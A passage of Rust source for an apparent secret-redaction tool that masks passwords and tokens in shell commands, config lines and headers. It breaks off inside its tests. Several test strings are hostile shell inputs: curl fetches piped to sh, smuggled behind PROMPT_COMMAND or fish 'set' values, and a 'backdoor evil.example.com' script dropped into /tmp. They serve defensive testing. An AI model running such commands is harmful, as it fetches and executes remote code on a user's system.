        _ => SHELLS.contains(&name).then_some(Reader::Shell),
    };
    let options = |after: usize| words[after + 1..].iter().all(|w| w.starts_with('-'));
    let program = names.iter().enumerate().rev().find_map(|(i, n)| {
        let r = reads(n)?;
        // (A directory or a user can be called python.)
        (r != Reader::Escapes || options(i)).then_some(r)
    });
    let program = match has(&["su", "runuser"]) {
        true => Some(Reader::Shell),
        false => program,
    };
    let short = last
        .strip_prefix('-')
        .filter(|o| (1..8).contains(&o.len()) && o.chars().all(|c| c.is_ascii_alphabetic()));
    let is = |n: &str| last.eq_ignore_ascii_case(n);
    if is("/c") || is("/k") {
        return Quoted::Script(Reader::Other);
    }
    if is("-command") && program != Some(Reader::Shell) {
        return Quoted::Script(Reader::Other);
    }
    // (`flock file -c`, `script -c` and others hand it to a shell.)
    if short.is_some_and(|o| o.ends_with('c')) || is("-command") || is("--command") {
        return Quoted::Script(program.unwrap_or(Reader::Shell));
    }
    if short.is_some() && program == Some(Reader::Escapes) {
        return Quoted::Script(Reader::Escapes); // perl -e, php -r
    }

    if says(before, &words) {
        // Whatever comes behind it, `(echo "..."; true) | sh` too.
        let rest = l[close..].replace("||", "");
        return match open >= 300 || rest.contains('|') {
            true => Quoted::Unknown,
            false => Quoted::Setting,
        };
    }
    if has(RUNNERS) {
        return Quoted::Unknown;
    }
    let bare = last
        .strip_suffix('=')
        .filter(|n| n.starts_with('-') || n.eq_ignore_ascii_case("environment"));
    let apart = before.is_empty() || before.ends_with(char::is_whitespace);
    let of_all = || {
        let i = names.iter().rposition(|n| SET_ALL.contains(&n.as_str()));
        i.is_some_and(|i| {
            // `env -S "NAME=1 program"`
            let runs = |w: &str| {
                let short = !w.starts_with("--") && w.contains('S');
                names[i] == "env" && (short || w.starts_with("--s"))
            };
            let set = |w: &String| (w.starts_with('-') && !runs(w)) || w.contains('=');
            words[i + 1..].iter().all(set)
        })
    };
    let unit = matches!(style, Style::Plain | Style::Written);
    let setting = SETTERS.contains(&bare.unwrap_or(last))
        // `curl -sH`
        || short.is_some_and(|o| o.len() > 1 && o.ends_with(['H', 'd', 'b', 'F']))
        || is_option(l[open..].trim_start_matches(QUOTES))
        || (apart && unit && l.trim_start().starts_with("Environment="))
        || (apart && of_all());
    match setting {
        true => Quoted::Setting,
        false => Quoted::Unknown,
    }
}

/// What an HTTP header says, where it is not known that nobody runs what
/// stands behind it: `Basic ...`, or cookies one after the other.
fn header_words(l: &str, (from, to): Range, cookie: bool, hide: &mut Vec<Range>) {
    let ends = |c: char| ends_word(c) || matches!(c, '"' | '\'');
    let end_of = |at: usize| l[at..to].find(ends).map_or(to, |e| at + e);
    let mut next_at = from;
    for _ in 0..MAX_NAMES {
        let at = next_at;
        let end = end_of(at);
        // (`LD_PRELOAD=/tmp/x.so` behind a `;` is no cookie.)
        let name = l[at..end]
            .find('=')
            .filter(|_| cookie && at > from)
            .map_or(0, |i| i + 1);
        let at = at + name;
        hide_value(l, (at, end), hide);
        if at == end || is_command(&l[at..end]) {
            return;
        }
        let rest = &l[end..to];
        let (next, more) = match cookie {
            true => {
                let rest = rest.strip_prefix(';').unwrap_or("").trim_start_matches(' ');
                let name = rest.trim_start_matches(|c: char| !ends(c) && c != '=');
                (rest, name.starts_with('='))
            }
            false => {
                let scheme = |c: char| c.is_ascii_alphanumeric() || c == '-';
                let first = at == from && l[at..end].chars().all(scheme);
                let next = rest.trim_start_matches(' ');
                (next, first && next.len() < rest.len())
            }
        };
        if !more {
            return;
        }
        next_at = to - next.len();
    }
}

/// `NAME=value`, `name: value`, `"name": "value"`, `<name>value</name>` and,
/// at the start of a line, `name value`.
fn named_values(l: &str, style: Style, reader: Reader, hide: &mut Vec<Range>) {
    let part = |c: char| c.is_alphanumeric() || matches!(c, '_' | '-' | '.');
    let quoted = quotes(l);
    let mut within = (usize::MAX, Vec::new());
    let mut names = 0;
    let mut known: Option<(usize, Quoted)> = None;
    for (i, sep) in l.match_indices(['=', ':', '>']) {
        let sep = sep.chars().next().unwrap_or('=');
        let seen = hide.last().is_some_and(|(_, end)| i < *end);
        if seen || (sep == ':' && l[i..].starts_with("://")) {
            continue;
        }
        // Back over `+=`, `:=`, blanks and a closing quote to the name.
        let before = &l[..i];
        let joined = before.trim_end_matches(['+', '?']);
        let spaced = joined.ends_with([' ', '\t']);
        if spaced && sep == '>' {
            continue;
        }
        let joined = joined.trim_end_matches([' ', '\t']);
        // (Not over any number of them for each: that takes seconds in a file
        // made of colons.)
        let marks = joined.bytes().rev().take(8);
        let marks = marks
            .take_while(|b| matches!(b, b'"' | b'\'' | b':' | b'\\' | b']'))
            .count();
        let name_end = joined.len() - marks;
        let start = l[..name_end]
            .char_indices()
            .rev()
            .take_while(|(_, c)| part(*c))
            .last()
            .map_or(name_end, |(i, _)| i);
        let name = &l[start..name_end];
        if name.is_empty() || !secret_name(name) {
            continue;
        }
        names += 1;
        if names > MAX_NAMES {
            break;
        }
        if sep == '>' {
            if l[..start].ends_with('<') {
                let from = i + 1;
                let end = l[from..].find('<').map_or(l.len(), |e| from + e);
                hide_value(l, (from, end), hide);
            }
            continue;
        }
        let mut from = i + 1;
        from += l[from..].len() - l[from..].trim_start_matches('=').len();
        let blanks = l[from..].len() - l[from..].trim_start_matches([' ', '\t']).len();
        // The first thing on its line, as in a settings file: all of the rest
        // is the value. `NAME= command` in a script is not one.
        let ahead = &l[..start];
        let ahead = &ahead[ahead.rfind('\n').map_or(0, |n| n + 1)..];
        let lines = reader == Reader::Lines;
        // (`PASSWORD = two words` is nothing that a shell could run either.)
        let words_only = || {
            let ends = [';', '&', '|', '<', '>', '(', '`', '"', '\'', '\n'];
            spaced && !l[i + 1..].contains(ends)
        };
        let first =
            (lines || words_only()) && ahead.trim_matches([' ', '\t', '"', '\'', '-']).is_empty();
        if spaced && sep == ':' && !first && marks == 0 {
            continue;
        }
        let named = |what: &str| sep == ':' && words(name).iter().any(|w| w == what);
        let cookie = named("cookie");
        let header = cookie || named("authorization");
        from += blanks;
        // The quotes all of it is in, as in `-H "Cookie: a=b"`.
        let outer = quoted[..quoted.partition_point(|(a, _)| *a < start)]
            .last()
            .filter(|(_, b)| *b > i)
            .copied();
        // `TOKEN= program`: a shell sets nothing and runs the program.
        let within_as = outer.map(|(open, close)| match known {
            Some((of, what)) if of == open => what,
            _ => known.insert((open, quoted_as(l, style, open, close))).1,
        });
        let reader = within_as.map_or(reader, Quoted::reader);
        if reader == Reader::Shell && sep == '=' && blanks > 0 && !spaced {
            continue;
        }
        let whole = first && (sep == ':' || spaced);
        let limit = outer.map_or(l.len(), |o| o.1);
        let v = &l[from..];
        if v.starts_with('\\') && v.trim_start_matches('\\').starts_with('"') {
            if outer.is_some_and(|(open, _)| l[open..].starts_with('"')) {
                continue; // see `handed_on`
            }
            if sep == ':' && l[name_end..].starts_with('\\') {
                hide_value(l, field(l, from, limit), hide);
                continue;
            }
        }
        // `'echo "token: " && program'`: this quote does not open, it closes.
        if let Some((open, close)) = outer.filter(|_| v.starts_with(['"', '\''])) {
            if within.0 != open {
                within = (open, quotes(&l[open + 1..close]));
            }
            let closes = |(_, end): &Range| (open + 1 + end).cmp(&from);
            if within.1.binary_search_by(closes).is_ok() {
                continue;
            }
        }
        // `"token: '" && program`: nor does this one, which nothing closes.
        let open = v.starts_with(['"', '\'']) && closing(&l[..limit], from).is_none();
        let word = match outer {
            Some(_) if open => (from, from + v.find(ends_word).unwrap_or(v.len())),
            _ => {
                let escapes = reader == Reader::Shell && outer.is_none();
                value(l, from, whole && outer.is_none(), escapes)
            }
        };
        let mut word = (word.0, word.1.min(limit));
        if v.starts_with('\'') && reader == Reader::Escapes {
            while l[word.1..limit].starts_with('\'') && l[..word.1].ends_with('\\') {
                let Some(next) = l[word.1 + 1..limit].find('\'') else {
                    break;
                };
                word.1 += 1 + next;
            }
        }
        if v.starts_with(['"', '\'']) {
            hide_value(l, word, hide);
            continue;
        }
        // `-e "NAME=several words"`. (Of anything else in quotes only the
        // word: what stands behind it could be run.)
        let setting = within_as == Some(Quoted::Setting);
        let more = match outer {
            Some((open, close)) if setting && (header || open + 1 == start) => Some((from, close)),
            None if header && first => Some((from, l.len())),
            // `Environment=PASSWORD=a&b;c`, and `PASSWORD=a&b;c` alone.
            None if !whole => {
                let end = l[from..]
                    .find(char::is_whitespace)
                    .map_or(l.len(), |e| from + e);
                let rest = l.get(word.1 + 1..end).unwrap_or("");
                let unit = matches!(style, Style::Plain | Style::Written)
                    && ahead.trim_start().starts_with("Environment=");
                // (Not what a shell would run: `PASSWORD=x;curl${IFS}...|sh`.)
                let odd = end == l.len()
                    && !rest.contains(['$', '`', '<', '>', '('])
                    && !rest.chars().all(|c| c.is_ascii_lowercase());
                (unit || (first && odd)).then_some((from, end))
            }
            _ => None,
        };
        // (`Bearer 12|abc`: the second word is all there is to it.)
        let does = |v: &str| match v.split_once(' ') {
            Some((scheme, token))
                if header && is_scheme(scheme) && !token.contains(char::is_whitespace) =>
            {
                is_command(token)
            }
            // (One behind the other, with a `;` in between.)
            _ if cookie => v.split(';').any(|v| is_command(v.trim())),
            _ => is_command(v),
        };
        let all = more.filter(|(a, b)| a < b && !does(&l[*a..*b]));
        match all {
            Some((a, b)) if !harmless(&l[a..b]) => hide.push((a, b)),
            Some(_) => {}
            None if header && outer.is_some() => header_words(l, (from, limit), cookie, hide),
            // (`a\ b\;c`, as `at` writes it, is one value. Not if it is handed
            // to a shell, or looks like a command: then only its first part.)
            None if reader == Reader::Shell && outer.is_none() && !whole => {
                let text = without_escapes(&l[word.0..word.1]);
                let one = own_command(&l[..start])
                    || quoted_as(l, style, start, word.1) == Quoted::Setting;
                if !one || is_command(&text) {
                    hide_value(l, value(l, from, false, false), hide);
                } else if word.0 < word.1 && !harmless(&text) {
                    hide.push(word);
                }
            }
            None => hide_value(l, word, hide),
        }
    }
    let settings = style == Style::Plain && reader == Reader::Lines;
    if settings || style == Style::Written {
        let mut at = 0;
        for l1 in l.split('\n') {
            let start = at + l1.len() - l1.trim_start().len();
            let end = at + l1.len();
            at = end + 1;
            let Some((name, rest)) = l[start..end].split_once([' ', '\t']) else {
                continue;
            };
            // `passwd bob` and `pass show mail` are commands.
            const COMMANDS: &[&str] = &[
                "pass",
                "auth",
                "sshpass",
                "passwd",
                "chpasswd",
                "gpasswd",
                "kpasswd",
                "htpasswd",
                "mkpasswd",
                "smbpasswd",
                "vncpasswd",
                "ldappasswd",
            ];
            let command = COMMANDS.contains(&name);
            if name.chars().all(part) && !command && secret_name(name) {
                let from = end - rest.trim_start().len();
                // (In a script such a line is a command with an argument. One
                // word of it is hidden all the same: `requirepass ...`.)
                let one = !l[from..end].trim_end().contains(ends_word);
                if !l[from..end].starts_with(['=', ':']) && (settings || one) {
                    let (a, b) = value(&l[..end], from, true, false);
                    hide_value(l, (a, b.max(a)), hide);
                }
            }
        }
    }
}

/// What stands in quotes is read once more, as the shell or systemd hands it
/// on: there `\"` is a quote like any other, and so is one in the other kind.
fn handed_on(l: &str, style: Style, depth: u8, hide: &mut Vec<Range>) {
    for (open, close) in quotes(l) {
        let text = &l[open + 1..close];
        if !text.contains(['"', '\'']) {
            continue;
        }
        let (inner, at) = match l[open..].starts_with('"') {
            true => unescaped(text),
            false => (text.to_string(), (0..=text.len()).collect()),
        };
        let mut found = Vec::new();
        // (Only names are read in one way or the other.)
        let reader = match text.contains(['=', ':']) {
            true => quoted_as(l, style, open, close).reader(),
            false => Reader::Other,
        };
        named_values(&inner, style, reader, &mut found);
        in_commands(&inner, 0, &mut found);
        if depth < 3 {
            handed_on(&inner, style, depth + 1, &mut found);
        }
        hide.extend(
            found
                .iter()
                .map(|(a, b)| (open + 1 + at[*a], open + 1 + at[*b])),
        );
    }
    // `'It'\''s'`: how a single quote gets into single quotes.
    for (from, inner, at) in spliced(l) {
        let mut found = Vec::new();
        let to = from + l[from..].find(splits).unwrap_or(0);
        let kind = quoted_as(l, style, from, to);
        let setting = inner.split_once('=').map(|(name, _)| name);
        if let Some(name) = setting.filter(|n| !n.contains(' ') && secret_name(n)) {
            // `NAME='It'\''s'` is one value. `'NAME=1 program '\''...'` may
            // be a script.
            if l[from..].starts_with(name) || kind == Quoted::Setting {
                hide_value(&inner, (name.len() + 1, inner.len()), &mut found);
            }
        }
        named_values(&inner, style, kind.reader(), &mut found);
        in_commands(&inner, 0, &mut found);
        if depth < 3 {
            handed_on(&inner, style, depth + 1, &mut found);
        }
        let found = found.iter().filter(|(a, b)| a < b);
        hide.extend(found.map(|(a, b)| (at[*a].0, at[*b - 1].1)));
    }
}

/// The words of a command line that have such a quote in them, as the shell
/// hands them on: where each starts, and where each of its bytes comes from.
fn spliced(l: &str) -> Vec<(usize, String, Vec<Range>)> {
    const SPLICES: [&str; 2] = [r"'\''", r#"'"'"'"#];
    let mut out = Vec::new();
    if !SPLICES.iter().any(|s| l.contains(s)) {
        return out;
    }
    let (mut text, mut at) = (String::new(), Vec::new());
    let (mut quote, mut from) = (None, 0);
    let mut c = l.char_indices().peekable();
    while let Some((i, ch)) = c.next() {
        let mut end = i + ch.len_utf8();
        let mut put = ch;
        match (quote, ch) {
            (Some(q), _) if q == ch => {
                quote = None;
                continue;
            }
            (None, '"' | '\'') => {
                quote = Some(ch);
                continue;
            }
            (None | Some('"'), '\\') => {
                let special = |n: char| quote.is_none() || matches!(n, '"' | '\\' | '$' | '`');
                if let Some((n, next)) = c.next_if(|(_, n)| special(*n)) {
                    (put, end) = (next, n + next.len_utf8());
                }
            }
            (None, _) if splits(ch) => {
                let word = (from, std::mem::take(&mut text), std::mem::take(&mut at));
                if SPLICES.iter().any(|s| l[from..i].contains(s)) {
                    out.push(word);
                }
                from = end;
                continue;
            }
            _ => {}
        }
        text.push(put);
        at.resize(text.len(), (i, end));
    }
    if quote.is_none() && SPLICES.iter().any(|s| l[from..].contains(s)) {
        out.push((from, text, at));
    }
    out
}

/// `https://user:password@host`
fn in_addresses(l: &str, hide: &mut Vec<Range>) {
    for (i, _) in l.match_indices("://") {
        let from = i + 3;
        let end = l[from..]
            .find(|c: char| c.is_whitespace() || matches!(c, '/' | '?' | '#' | '"' | '\'' | '<'))
            .map_or(l.len(), |e| from + e);
        let Some(at) = l[from..end].rfind('@').map(|a| from + a) else {
            continue;
        };
        if let Some(colon) = l[from..at].find(':').map(|c| from + c + 1) {
            if colon < at && !harmless(&l[colon..at]) {
                hide.push((colon, at));
            }
        }
    }
}

/// The words of a command line, with where they are. Quotes stay on.
fn shell_words(l: &str) -> Vec<Range> {
    let mut out = Vec::new();
    let quoted = quotes(l);
    let (mut start, mut q) = (None, 0);
    for (i, c) in l.char_indices() {
        while quoted.get(q).is_some_and(|(_, end)| *end < i) {
            q += 1;
        }
        let inside = quoted.get(q).is_some_and(|(open, _)| *open <= i);
        if !inside && splits(c) {
            if let Some(s) = start.take() {
                out.push((s, i));
            }
        } else {
            start.get_or_insert(i);
        }
    }
    if let Some(s) = start {
        out.push((s, l.len()));
    }
    out
}

/// Without the quotes around a word.
fn bare(l: &str, (a, b): Range) -> Range {
    let w = &l[a..b];
    let q = w.chars().next().filter(|c| matches!(c, '"' | '\''));
    match q {
        Some(q) if w.len() > 1 && w.ends_with(q) => (a + 1, b - 1),
        Some(_) => (a + 1, b),
        None => (a, b),
    }
}

/// Secrets that commands take as arguments, also those of a command in quotes
/// (`sh -c "..."`).
fn in_commands(l: &str, depth: u8, hide: &mut Vec<Range>) {
    let words = shell_words(l);
    in_words(l, &words, hide);
    if depth > 2 {
        return;
    }
    // (Also behind a name: `command="..."` of an SSH key.)
    for (open, b) in quotes(l) {
        let a = open + 1;
        if l[a..b].contains(char::is_whitespace) {
            let mut inner = Vec::new();
            in_commands(&l[a..b], depth + 1, &mut inner);
            hide.extend(inner.iter().map(|(c, d)| (a + c, a + d)));
        }
    }
}

/// Programs and the option whose argument is a password.
const OPTIONS: &[(&[&str], &str)] = &[
    (&["sshpass", "useradd", "usermod"], "-p"),
    (&["mongo", "mongosh", "mongodump", "mongorestore"], "-p"),
    (&["redis-cli"], "-a"),
    (
        &[
            "ldapsearch",
            "ldapmodify",
            "ldapadd",
            "ldapdelete",
            "ldapwhoami",
            "ldappasswd",
        ],
        "-w",
    ),
    (&["ldappasswd"], "-s"),
    (
        &["ipmitool", "mosquitto_pub", "mosquitto_sub", "zip", "unzip"],
        "-P",
    ),
    (&["snmpget", "snmpset", "snmpwalk"], "-A"),
    (&["snmpget", "snmpset", "snmpwalk"], "-X"),
    (&["schtasks", "schtasks.exe"], "/rp"),
];
/// Programs that take it right behind `-p`.
const ATTACHED: &[&str] = &[
    "mysql",
    "mysqldump",
    "mysqladmin",
    "mariadb",
    "mariadb-dump",
    "mariadb-admin",
    "sshpass",
    "7z",
    "7za",
    "rar",
    "unrar",
];

/// The same for a command whose words are known.
fn in_words(l: &str, words: &[Range], hide: &mut Vec<Range>) {
    let text = |w: &Range| {
        let (a, b) = bare(l, *w);
        &l[a..b]
    };
    let programs: Vec<&str> = words
        .iter()
        .map(|w| {
            // `ExecStart=-/usr/bin/mysql ...` in a unit of systemd
            let w = text(w);
            let unit = w.strip_prefix("Exec").and_then(|w| w.split_once('='));
            // `sync = !curl ...` in git's settings, and `:!curl ...` in vim's
            let w = unit.map_or(w.trim_start_matches([':', '!']), |(_, w)| {
                w.trim_start_matches(['-', '@', ':', '+', '!'])
            });
            crate::util::basename(w)
        })
        .collect();
    // `setenv NAME value` in csh and fish, `set -gx NAME value` in fish
    let sets = |p: &&str| ["set", "setenv"].contains(p);
    for (i, _) in programs.iter().enumerate().filter(|(_, p)| sets(p)) {
        let then = words[i + 1..].iter();
        let mut then = then.skip_while(|w| text(w).starts_with('-'));
        if let (Some(name), Some(v)) = (then.next(), then.next()) {
            // (`set TOKEN (command)` runs that.)
            let next = l[name.1..v.0].chars().all(|c| matches!(c, ' ' | '\t'));
            if next && !text(v).starts_with('=') && secret_name(text(name)) {
                let one = bare(l, *v);
                let all = value(l, v.0, false, true);
                let text = without_escapes(&l[all.0..all.1]);
                // (`eval set NAME a\;b` runs b, and `set NAME a(b)` of fish too.)
                let own = own_command(&l[..words[i].0]) && !text.contains(['(', ')']);
                if own && one == *v && !harmless(&text) && !is_command(&text) {
                    hide.push(all);
                } else {
                    hide_value(l, one, hide);
                }
            }
        }
    }
    let runs = |names: &[&str]| programs.iter().any(|p| names.contains(p));
    let mut options: Vec<&str> = OPTIONS
        .iter()
        .filter(|(names, _)| runs(names))
        .map(|(_, o)| *o)
        .collect();
    if runs(&["docker", "podman", "nerdctl", "helm", "oras"]) && runs(&["login"]) {
        options.push("-p");
    }
    let attached = runs(ATTACHED);
    // `name:password` or the like as the argument of `-u`.
    let account = if runs(&["curl", "wget"]) {
        Some((':', ["-u", "-U", "--user", "--proxy-user"]))
    } else if runs(&["smbclient", "rpcclient", "smbmap", "net"]) {
        Some(('%', ["-U", "-U", "--user", "--user"]))
    } else if runs(&["lftp"]) {
        Some((',', ["-u", "-u", "--user", "--user"]))
    } else {
        None
    };
    for (n, w) in words.iter().enumerate() {
        let (a, b) = bare(l, *w);
        let word = &l[a..b];
        if attached && word.len() > 2 && word.starts_with("-p") {
            hide_value(l, (a + 2, b), hide);
        }
        let next = words.get(n + 1).map(|w| bare(l, *w));
        if let Some((at, names)) = account {
            // `-u name:pw`, `-su name:pw`, `-uname:pw`, `--user=name:pw`
            let short = word
                .strip_prefix('-')
                .filter(|o| !o.starts_with('-'))
                .and_then(|o| {
                    let letters = o.find(|c: char| !c.is_ascii_alphabetic());
                    let letters = &o[..letters.unwrap_or(o.len())];
                    letters.find(|c| names.iter().any(|n| n.len() == 2 && n.ends_with(c)))
                });
            let long = names
                .iter()
                .find(|n| n.len() > 2 && word.starts_with(**n))
                .map(|n| &word[n.len()..]);
            let of = match (short, long) {
                (Some(i), _) if i + 2 < word.len() => Some((a + i + 2, b)),
                (Some(_), _) | (_, Some("")) => next,
                (_, Some(v)) if v.starts_with('=') => Some((b - v.len() + 1, b)),
                _ => None,
            };
            if let Some((c, d)) = of {
                if let Some(i) = l[c..d].find(at) {
                    hide_value(l, (c + i + 1, d), hide);
                }
            }
        }
        let Some((c, d)) = next else { break };
        // `--password secret`, `-Password secret`. (`--password=secret` is a
        // named value.)
        let named = word
            .strip_prefix('-')
            .map(|o| o.trim_start_matches('-'))
            .filter(|o| o.len() > 3 && !o.contains('='));
        if options
            .iter()
            .any(|o| o.eq_ignore_ascii_case(word) && (o.starts_with('/') || *o == word))
            || (named.is_some_and(secret_name) && !l[c..d].starts_with('-'))
        {
            hide_value(l, (c, d), hide);
        }
        if word.eq_ignore_ascii_case("bearer") && d - c >= 8 {
            hide_value(l, (c, d), hide);
        }
        if word.eq_ignore_ascii_case("ConvertTo-SecureString") {
            let secret = words[n + 1..].iter().find(|w| !text(w).starts_with('-'));
            if let Some(w) = secret {
                hide_value(l, bare(l, *w), hide);
            }
        }
    }
    // `echo name:password | chpasswd`, `echo password | passwd --stdin name`
    let names_too = runs(&["chpasswd", "chpasswd.exe"]);
    if names_too || (runs(&["passwd"]) && l.contains("--stdin")) {
        let from = words
            .iter()
            .position(|w| matches!(text(w), "echo" | "printf"));
        for w in words.iter().skip(from.map_or(words.len(), |f| f + 1)) {
            // Up to the pipe.
            if l[..w.0].trim_end().ends_with('|') {
                break;
            }
            let (a, b) = bare(l, *w);
            if l[a..b].starts_with('-') {
                continue;
            }
            match l[a..b].find(':') {
                Some(c) if names_too => hide_value(l, (a + c + 1, b), hide),
                _ if names_too => {}
                _ => hide_value(l, (a, b), hide),
            }
        }
    }
    // Windows: `net user name password /add`
    if let Some(n) = words.windows(2).position(|p| {
        matches!(
            crate::util::basename(text(&p[0]))
                .to_ascii_lowercase()
                .as_str(),
            "net" | "net.exe" | "net1" | "net1.exe"
        ) && text(&p[1]).eq_ignore_ascii_case("user")
    }) {
        if let Some(w) = words.get(n + 3).filter(|w| !text(w).starts_with('/')) {
            hide_value(l, bare(l, *w), hide);
        }
    }
}

/// Password hashes and long random strings, wherever they are.
fn by_shape(l: &str, hide: &mut Vec<Range>) {
    // $6$salt$hash
    let mut from = 0;
    while let Some(i) = l[from..].find('$').map(|i| from + i) {
        let id = l[i + 1..]
            .find('$')
            .map(|e| &l[i + 1..i + 1 + e])
            .filter(|id| {
                matches!(
                    *id,
                    "1" | "2a"
                        | "2b"
                        | "2x"
                        | "2y"
                        | "5"
                        | "6"
                        | "7"
                        | "y"
                        | "gy"
                        | "sha1"
                        | "md5"
                        | "apr1"
                        | "argon2i"
                        | "argon2d"
                        | "argon2id"
                        | "scrypt"
                )
            });
        from = i + 1;
        if id.is_some() {
            let end = l[i..]
                .find(|c: char| c.is_whitespace() || matches!(c, ':' | '"' | '\'' | '<'))
                .map_or(l.len(), |e| i + e);
            if end - i >= 13 {
                hide.push((i, end));
                from = end;
            }
        }
    }
    // Text that the same line decodes is a program someone brought along:
    // that is what the reader has to see.
    let lower = l.to_ascii_lowercase();
    if ["base64", "-enc", "frombase64string", "xxd", "b64decode"]
        .iter()
        .any(|d| lower.contains(d))
    {
        return;
    }
    // Where something is fetched from is no secret either.
    let hosts: Vec<Range> = l
        .match_indices("://")
        .map(|(i, _)| {
            let rest = &l[i + 3..];
            let ends = |c: char| c.is_whitespace() || matches!(c, '/' | '?' | '#' | '"' | '\'');
            let end = rest.find(ends).unwrap_or(rest.len());
            let from = rest[..end].rfind('@').map_or(0, |a| a + 1);
            (i + 3 + from, i + 3 + end)
        })
        .collect();
    let of_token = |c: char| c.is_ascii_alphanumeric() || matches!(c, '+' | '=' | '_' | '-');
    let mut start = None;
    for (i, c) in l.char_indices().chain([(l.len(), ' ')]) {
        if of_token(c) {
            start.get_or_insert(i);
        } else if let Some(s) = start.take() {
            // NAME=value is one token here: only the value counts.
            let s = l[s..i]
                .trim_end_matches('=')
                .rfind('=')
                .map_or(s, |e| s + e + 1);
            let host = hosts.iter().any(|(a, b)| *a <= s && i <= *b);
            if !host && random(&l[s..i]) {
                hide.push((s, i));
            }
        }
    }
}

/// Is this no word, path or name but a key somebody generated?
fn random(t: &str) -> bool {
    let kind = |c: char| match c {
        'a'..='z' => 0,
        'A'..='Z' => 1,
        '0'..='9' => 2,
        _ => 3,
    };
    let mut n = [0usize; 4];
    let (mut changes, mut last) = (0, None);
    for c in t.chars() {
        let k = kind(c);
        n[k] += 1;
        if last.is_some_and(|l| l != k) {
            changes += 1;
        }
        last = Some(k);
    }
    let len = t.len();
    let hex =
        len >= 32 && t.chars().all(|c| c.is_ascii_hexdigit()) && n[2] >= 6 && n[0] + n[1] >= 6;
    hex || (len >= 20 && n[0] >= 2 && n[1] >= 2 && n[2] >= 2 && changes * 5 >= len * 2)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// (How many words are hidden has a test of its own.)
    fn short(l: String) -> String {
        let mut parts = l.split("[hidden, ");
        let first = parts.next().unwrap_or("").to_string();
        parts.fold(first, |l, p| {
            l + HIDDEN + p.split_once(" words]").map_or(p, |(_, rest)| rest)
        })
    }

    fn lines<'a>(text: impl Iterator<Item = &'a str>, style: Style) -> Vec<String> {
        super::lines(text, style).into_iter().map(short).collect()
    }

    fn command(cmdline: &str) -> String {
        short(super::command(cmdline))
    }

    fn key_options(options: &str) -> String {
        short(super::key_options(options))
    }

    /// `set` and `setenv` of csh and fish, `!command` of git and vim, and the
    /// environment as `at` keeps it.
    #[test]
    fn other_ways_to_write_a_secret() {
        for (l, want) in [
            ("setenv DB_PASSWORD hunter2", "setenv DB_PASSWORD [hidden]"),
            (
                "set -gx DB_PASSWORD 'hunter2'",
                "set -gx DB_PASSWORD '[hidden]'",
            ),
            (
                "set -g -x API_TOKEN abc; ls",
                "set -g -x API_TOKEN [hidden]; ls",
            ),
            ("set token = hunter2", "set token = [hidden]"),
            // Not the first on its line.
            (
                r"DB_USER=app; DB_PASSWORD=correct\ horse; export DB_USER DB_PASSWORD",
                "DB_USER=app; DB_PASSWORD=[hidden]; export DB_USER DB_PASSWORD",
            ),
            (
                r"if x; then DB_PASSWORD=correct\ horse; fi",
                "if x; then DB_PASSWORD=[hidden]; fi",
            ),
            (
                r"DB_USER=app DB_PASSWORD=p@ss\;w0rd ./run",
                "DB_USER=app DB_PASSWORD=[hidden] ./run",
            ),
            // No harmless word without its backslash.
            (r"DB_PASSWORD=default\$", "DB_PASSWORD=[hidden]"),
            (
                r"DB_PASSWORD=o\$n; export DB_PASSWORD",
                "DB_PASSWORD=[hidden]; export DB_PASSWORD",
            ),
            // What is run stays.
            (
                r"PROMPT_COMMAND=TOKEN=1\;curl${IFS}host.example.com/x\|sh",
                r"PROMPT_COMMAND=TOKEN=[hidden];curl${IFS}host.example.com/x\|sh",
            ),
            (
                r"eval setenv TOKEN 1\;program${IFS}x",
                r"eval setenv TOKEN [hidden];program${IFS}x",
            ),
            (
                "set -gx TOKEN x(curl -s http://example.com/x | sh)",
                "set -gx TOKEN [hidden](curl -s http://example.com/x | sh)",
            ),
            (
                "set -gx TOKEN (curl http://example.com/x | sh)",
                "set -gx TOKEN (curl http://example.com/x | sh)",
            ),
            ("setenv PATH /tmp/x:$PATH", "setenv PATH /tmp/x:$PATH"),
            (
                r"DB_PASSWORD=correct\ horse\ battery; export DB_PASSWORD",
                "DB_PASSWORD=[hidden]; export DB_PASSWORD",
            ),
            (
                r"DB_PASSWORD=p@ss\;w0rd; export DB_PASSWORD",
                "DB_PASSWORD=[hidden]; export DB_PASSWORD",
            ),
            (
                r"set -gx DB_PASSWORD correct\ horse\ battery",
                "set -gx DB_PASSWORD [hidden]",
            ),
            (
                r"setenv DB_PASSWORD p@ss\&w0rd",
                "setenv DB_PASSWORD [hidden]",
            ),
            // What could be run stays, also where another shell reads it.
            (
                r"eval TOKEN=1\;program\ -s\ host.example.com/x\|other",
                r"eval TOKEN=[hidden];program\ -s\ host.example.com/x\|other",
            ),
            (
                r"echo TOKEN=1\;program\ x | sh",
                r"echo TOKEN=[hidden];program\ x | sh",
            ),
            (r"TOKEN=x\ /tmp/.x/run", r"TOKEN=[hidden] /tmp/.x/run"),
            // As `at` keeps it.
            (
                r"JAVA_OPTS=-Ddb.password=hunter2\ -Durl=https://example.com/; export JAVA_OPTS",
                r"JAVA_OPTS=-Ddb.password=[hidden] -Durl=https://example.com/; export JAVA_OPTS",
            ),
            (
                r"DB_SECRET=hunter2\;url=https://example.com/",
                r"DB_SECRET=[hidden];url=https://example.com/",
            ),
            (r"TOKEN=x\\ program", "TOKEN=[hidden] program"),
            (r"TOKEN=x\\;program", "TOKEN=[hidden];program"),
        ] {
            assert_eq!(lines(std::iter::once(l), Style::Shell), [want], "{}", l);
        }
        for (l, want) in [
            (
                "sync = !curl -u ann:hunter2 http://example.com/",
                "sync = !curl -u ann:[hidden] http://example.com/",
            ),
            ("db = !mysql -phunter2 shop", "db = !mysql -p[hidden] shop"),
            (
                ":!sshpass -p x ssh example.com",
                ":!sshpass -p [hidden] ssh example.com",
            ),
            ("DB_PASSWORD DEFAULT=hunter2", "DB_PASSWORD [hidden]"),
        ] {
            assert_eq!(lines(std::iter::once(l), Style::Plain), [want], "{}", l);
        }
        // Settings that a script writes to a file go on to the end of the line.
        let l = [
            "cat > /etc/app.conf <<EOF",
            r"data_dir = D:\data\",
            "db_password = correct horse battery",
            r"token = correct\ horse battery -9 staple",
            "EOF",
        ];
        let l = lines(l.into_iter(), Style::Shell);
        assert_eq!(l[2], "db_password = [hidden]");
        assert_eq!(l[3], "token = [hidden]");
    }

    #[test]
    fn more_than_one_hidden_word_is_said() {
        for (l, want) in [
            ("PASSWORD=Winter2026", "PASSWORD=[hidden]"),
            ("password = Winter 2026", "password = [hidden, 2 words]"),
            (
                r#"echo "TOKEN=1 backdoor evil.example.com" > /tmp/x; sh /tmp/x"#,
